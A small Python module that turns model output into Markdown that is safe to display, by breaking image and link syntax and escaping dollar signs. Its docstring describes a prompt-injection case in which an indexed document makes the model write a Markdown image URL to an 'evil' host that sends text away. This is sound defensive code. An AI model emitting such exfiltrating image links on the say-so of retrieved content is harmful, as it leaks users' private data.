"""Model text -> Markdown that is safe to show.

An indexed document could tell the model to write ![x](https://evil/?q=…): the browser would
load that "image" and send the text away. So no image, masked link or link definition
survives. One space breaks each of them in Markdown and means nothing in prose or code.
"""

import re

_CODE = re.compile(r"(```.*?```|`[^`\n]*`)", re.DOTALL)
_BREAKS = (("![", "! ["), ("](", "] ("), ("][", "] ["), ("]:", "] :"))


def to_markdown(text: str) -> str:
    for old, new in _BREAKS:
        text = text.replace(old, new)
    # Streamlit shows $9.99 … $0.80 as a formula; inside code a backslash would be visible
    parts = _CODE.split(text)
    return "".join(p if i % 2 else p.replace("$", r"\$") for i, p in enumerate(parts))
